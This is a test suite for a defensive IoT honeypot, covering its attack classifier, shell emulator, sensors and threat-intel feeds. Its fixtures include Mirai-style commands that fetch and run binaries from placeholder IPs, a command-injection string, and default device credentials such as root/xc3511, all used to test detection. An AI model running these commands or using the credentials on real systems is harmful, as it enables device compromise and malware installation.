"""Unit + integration tests for the ML engine, honeypot internals, intel feeds and demo API."""

from __future__ import annotations

import asyncio
import json
import socket
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

import _env  # noqa: F401  (must come first: sets sys.path)
import httpx

from app.ml_engine import classifier
from app.ml_engine.dataset import ATTACK_TYPES, FEATURE_COLUMNS, build_dataset
from app.ml_engine.feature_extractor import extract_features


class MlEngineTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.tmp = tempfile.TemporaryDirectory()
        _env.point_to(Path(cls.tmp.name))
        from app.ml_engine.train import train_model

        train_model(verbose=False)
        classifier.load_model(force_reload=True)

    @classmethod
    def tearDownClass(cls) -> None:
        cls.tmp.cleanup()

    def test_feature_vector_matches_columns(self) -> None:
        vec = extract_features({"protocol": "telnet", "event_type": "authentication", "failed_logins": 9,
                                "username": "root", "password": "xc3511"})[0]
        self.assertEqual(len(vec), len(FEATURE_COLUMNS))
        named = dict(zip(FEATURE_COLUMNS, vec))
        self.assertEqual((named["is_telnet"], named["default_credential"], named["is_authentication"]), (1, 1, 1))

    def test_canonical_attacks_are_classified(self) -> None:
        cases = {
            "brute_force": {"protocol": "telnet", "event_type": "authentication", "failed_logins": 35,
                            "username": "root", "password": "admin"},
            "port_scan": {"protocol": "tcp", "event_type": "port_scan", "unique_ports": 40},
            "malware_drop": {"protocol": "telnet", "event_type": "command_execution", "failed_logins": 1,
                             "shell_command": "cd /tmp; wget http://198.51.100.9/m.arm7 -O m; chmod 777 m; ./m",
                             "payload_url": "http://198.51.100.9/m.arm7"},
            "command_injection": {"protocol": "http", "event_type": "command_execution",
                                  "shell_command": "ping 127.0.0.1; /bin/sh -c id"},
        }
        for expected, event in cases.items():
            self.assertEqual(classifier.explain_prediction(event)["attack_type"], expected, expected)

    def test_prediction_is_explainable(self) -> None:
        out = classifier.explain_prediction({"protocol": "ssh", "event_type": "authentication", "failed_logins": 12})
        self.assertAlmostEqual(sum(out["probabilities"].values()), 1.0, places=2)
        self.assertEqual(set(out["features"]), set(FEATURE_COLUMNS))
        self.assertIn("anomaly_score", out)

    def test_extreme_behaviour_is_flagged_novel(self) -> None:
        weird = {"protocol": "mqtt", "event_type": "port_scan", "failed_logins": 90000, "unique_ports": 60000,
                 "shell_command": "x" * 400}
        self.assertTrue(classifier.explain_prediction(weird)["is_novel"])

    def test_model_file_is_plain_json_with_metrics(self) -> None:
        raw = classifier.MODEL_PATH.read_text(encoding="utf-8")
        data = json.loads(raw)  # pickle would fail here
        self.assertGreater(data["metrics"]["held_out_test"]["accuracy"], 0.8)
        self.assertEqual(set(data["metrics"]["held_out_test"]["labels"]), set(ATTACK_TYPES))

    def test_dataset_is_deterministic(self) -> None:
        self.assertEqual(build_dataset(), build_dataset())


class ShellEmulatorTests(unittest.TestCase):
    def test_mirai_bot_check_and_no_network_access(self) -> None:
        from app.collector.shell_emulator import ShellEmulator

        def boom(*_a, **_k):
            raise AssertionError("shell emulator must never open sockets")

        with mock.patch.object(socket.socket, "connect", boom), mock.patch("socket.create_connection", boom):
            shell = ShellEmulator()
            self.assertIn("MIRAI: applet not found", shell.run("/bin/busybox MIRAI"))
            out = shell.run("cd /tmp; wget http://203.0.113.9/x.sh -O x && chmod +x x && ./x")
            self.assertIn("saved", out)
            self.assertIn("armv7l", shell.run("uname -a"))


class HoneypotInternalsTests(unittest.TestCase):
    def test_login_policy(self) -> None:
        from app.collector.honeypot import _accept_login

        self.assertTrue(_accept_login("root", "xc3511", 0))        # Mirai default pair
        self.assertFalse(_accept_login("alice", "Tr0ub4dor&3", 0))  # not a default pair, 1st try
        self.assertTrue(_accept_login("alice", "whatever", 2))      # gives in on 3rd try
        self.assertFalse(_accept_login("", "x", 5))

    def test_behaviour_tracker_windows_scans_and_failures(self) -> None:
        from app.collector.honeypot import BehaviourTracker

        t = BehaviourTracker(window=100)
        self.assertEqual(t.record("1.2.3.4", 23, 2, now=0), (2, 1))
        self.assertEqual(t.record("1.2.3.4", 22, 3, now=10), (5, 2))
        self.assertEqual(t.record("1.2.3.4", 80, 0, now=500), (0, 1))  # old hits expired
        self.assertEqual(t.record("9.9.9.9", 23, 1, now=500), (1, 1))  # other IPs isolated

    def test_mqtt_parser_extracts_credentials_and_topics(self) -> None:
        from app.collector.honeypot import HoneypotManager

        cid, user, pw = b"bot1", b"admin", b"hunter2"
        body = (b"\x00\x04MQTT\x04\xc2\x00\x3c" + len(cid).to_bytes(2, "big") + cid
                + len(user).to_bytes(2, "big") + user + len(pw).to_bytes(2, "big") + pw)
        pub_body = len(b"cmd").to_bytes(2, "big") + b"cmd" + b"wget http://x"
        data = b"\x10" + bytes([len(body)]) + body + b"\x30" + bytes([len(pub_body)]) + pub_body
        info = HoneypotManager.parse_mqtt(data)
        self.assertEqual((info["client_id"], info["username"], info["password"]), ("bot1", "admin", "hunter2"))
        self.assertEqual(info["topics"], ["cmd"])
        self.assertTrue(info["payload"].startswith("wget"))
        self.assertEqual(HoneypotManager.parse_mqtt(b"\xff\xff"), HoneypotManager.parse_mqtt(b"\xff\xff"))  # no crash

    def test_blocklisted_ip_is_dropped_but_loopback_is_exempt(self) -> None:
        from app.collector import honeypot as hp

        manager = hp.HoneypotManager()
        with mock.patch.object(hp, "is_ip_blocked", return_value=True):
            self.assertEqual(manager._drop_reason("198.51.100.5"), "blocklisted")
            self.assertEqual(manager._drop_reason("127.0.0.1"), "")
        with mock.patch.object(hp, "is_ip_blocked", return_value=False):
            self.assertEqual(manager._drop_reason("198.51.100.5"), "")
        manager._active = hp.settings.honeypot_max_connections
        self.assertEqual(manager._drop_reason("198.51.100.5"), "connection-limit")


class _DbTestCase(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp_path = Path(self._tmp.name)
        _env.point_to(self.tmp_path)
        from app.database.db import init_db

        init_db()
        classifier.MODEL_PATH = _env.BACKEND_DIR / "models" / "attack_classifier.json"
        classifier.load_model(force_reload=True)

    async def asyncTearDown(self) -> None:
        self._tmp.cleanup()

    async def ingest(self, **kw):
        from app.collector.log_collector import process_event

        base = {"protocol": "telnet", "event_type": "command_execution", "sensor_name": "DEMO test"}
        return await process_event({**base, **kw}, write_log=False, broadcast=False)


class IntelEngineTests(_DbTestCase):
    async def test_campaign_clustering_profiles_and_feeds(self) -> None:
        from app.threat_intel import intel_engine as intel

        cmd = "wget http://203.0.113.99/bins/mirai.arm7 -O m; chmod +x m; ./m"
        for ip in ("198.51.100.10", "198.51.100.11", "198.51.100.12"):
            await self.ingest(source_ip=ip, shell_command=cmd, username="root", password="xc3511", failed_logins=2)
        await self.ingest(source_ip="198.51.100.20", event_type="port_scan", protocol="tcp", unique_ports=30)
        await self.ingest(source_ip="10.0.0.5", shell_command=cmd)  # private: must stay out of feeds

        camps = intel.campaigns()
        self.assertEqual(len(camps), 1)
        self.assertEqual(camps[0]["attacker_count"], 4)  # includes the private host that hit the same infra
        self.assertIn("Mirai", camps[0]["malware_families"])

        profiles = {p["ip"]: p for p in intel.attacker_profiles()}
        self.assertEqual(profiles["198.51.100.10"]["kill_chain_stage"], "Installation / C2")
        self.assertEqual(profiles["198.51.100.20"]["kill_chain_stage"], "Reconnaissance")

        feed = intel.blocklist_text(min_risk=0)
        self.assertIn("198.51.100.10", feed)
        self.assertNotIn("10.0.0.5", feed)
        self.assertIn("url,http://203.0.113.99/bins/mirai.arm7", intel.iocs_csv())

        creds = intel.credential_stats()
        self.assertEqual(creds["top_pairs"][0]["value"], "root / xc3511")
        self.assertGreater(creds["default_credential_ratio"], 0.9)

    async def test_stix_bundle_is_structurally_valid(self) -> None:
        from app.threat_intel import intel_engine as intel

        await self.ingest(source_ip="198.51.100.30", shell_command="wget http://203.0.113.99/x -O x")
        bundle = intel.stix_bundle()
        self.assertEqual(bundle["type"], "bundle")
        kinds = {o["type"] for o in bundle["objects"]}
        self.assertTrue({"identity", "indicator", "attack-pattern", "relationship", "report"} <= kinds)
        ids = [o["id"] for o in bundle["objects"]]
        self.assertEqual(len(ids), len(set(ids)))
        for o in bundle["objects"]:
            self.assertEqual(o["spec_version"], "2.1")
            if o["type"] == "indicator":
                self.assertTrue(o["pattern"].startswith("[") and o["pattern_type"] == "stix")
        try:
            import stix2

            stix2.parse(bundle)  # strict validation when the library is available
        except ImportError:
            pass

    async def test_auto_containment_blocks_public_attackers_but_not_loopback(self) -> None:
        from app.database.db import is_ip_blocked

        hot = {"shell_command": "cd /tmp; wget http://203.0.113.99/mirai.arm7 -O m; chmod 777 m; ./m",
               "failed_logins": 15, "unique_ports": 6}
        attacker = await self.ingest(source_ip="198.51.100.77", **hot)
        local = await self.ingest(source_ip="127.0.0.1", **hot)
        self.assertGreaterEqual(attacker["risk_score"], 80)
        self.assertTrue(attacker["auto_blocked"])
        self.assertTrue(is_ip_blocked("198.51.100.77"))
        self.assertFalse(local["auto_blocked"])
        self.assertFalse(is_ip_blocked("127.0.0.1"))


class LiveSensorTests(_DbTestCase):
    """Real TCP sessions against real listening sockets."""

    async def asyncSetUp(self) -> None:
        await super().asyncSetUp()
        _env.point_to(self.tmp_path, HONEYPOT_TELNET_PORT="24231", HONEYPOT_SSH_PORT="24221",
                      HONEYPOT_HTTP_PORT="24088", HONEYPOT_MQTT_PORT="24831")
        from app.collector import honeypot as hp

        self.manager = hp.HoneypotManager()
        await self.manager.start()

    async def asyncTearDown(self) -> None:
        await self.manager.stop()
        await super().asyncTearDown()

    async def _events(self, expected: int):
        from app.database.db import list_events

        for _ in range(40):
            events = list_events(50)
            if len(events) >= expected:
                return events
            await asyncio.sleep(0.1)
        return list_events(50)

    async def test_telnet_session_captures_credentials_and_commands(self) -> None:
        r, w = await asyncio.open_connection("127.0.0.1", 24231)
        await asyncio.wait_for(r.read(200), 2)
        for line in ("root", "xc3511", "uname -a", "wget http://203.0.113.99/a.sh -O a", "exit"):
            w.write(f"{line}\r\n".encode())
            await w.drain()
            await asyncio.sleep(0.1)
        w.close()
        ev = (await self._events(1))[0]
        self.assertEqual((ev["username"], ev["password"]), ("root", "xc3511"))
        self.assertIn("uname -a", ev["shell_command"])
        self.assertEqual(ev["payload_url"], "http://203.0.113.99/a.sh")
        self.assertEqual(ev["attack_type"], "malware_drop")

    async def test_ssh_password_and_exec_command_captured(self) -> None:
        import asyncssh

        async with asyncssh.connect("127.0.0.1", 24221, username="admin", password="admin",
                                    known_hosts=None) as conn:
            res = await conn.run("cat /proc/cpuinfo", check=False)
            self.assertIn("ARMv7", res.stdout)
        ev = (await self._events(1))[0]
        self.assertEqual((ev["protocol"], ev["username"], ev["password"]), ("ssh", "admin", "admin"))
        self.assertIn("/proc/cpuinfo", ev["shell_command"])

    async def test_port_sweep_across_sensors_is_aggregated(self) -> None:
        for port in (24231, 24088, 24831):
            _, w = await asyncio.open_connection("127.0.0.1", port)
            w.close()
            await asyncio.sleep(0.05)
        await asyncio.sleep(2.5)  # telnet idle-read timeout
        events = await self._events(3)
        self.assertGreaterEqual(max(e["unique_ports"] for e in events), 3)


class DemoApiTests(_DbTestCase):
    async def test_simulation_runs_and_reset_requires_confirmation(self) -> None:
        from app.main import create_app

        client = httpx.AsyncClient(transport=httpx.ASGITransport(app=create_app()), base_url="http://t")
        async with client:
            self.assertEqual((await client.post("/api/demo/simulate?scenario=nope")).status_code, 404)
            started = await client.post("/api/demo/simulate?scenario=recon_sweep&speed=20")
            self.assertEqual(started.status_code, 200)
            self.assertEqual((await client.post("/api/demo/simulate?scenario=recon_sweep")).status_code, 409)
            for _ in range(50):
                status = (await client.get("/api/demo/status")).json()
                if not status["running"]:
                    break
                await asyncio.sleep(0.1)
            self.assertEqual(status["progress"], status["total"])
            self.assertGreater((await client.get("/api/stats")).json()["total_events"], 0)
            self.assertEqual((await client.post("/api/demo/reset")).status_code, 400)
            self.assertEqual((await client.post("/api/demo/reset?confirm=true")).status_code, 200)
            self.assertEqual((await client.get("/api/stats")).json()["total_events"], 0)

            for path in ("summary", "profiles", "campaigns", "credentials", "mitre"):
                self.assertEqual((await client.get(f"/api/intel/{path}")).status_code, 200, path)
            for path in ("feed/blocklist.txt", "feed/iocs.csv", "feed/stix.json"):
                self.assertEqual((await client.get(f"/api/intel/{path}")).status_code, 200, path)


if __name__ == "__main__":
    unittest.main()
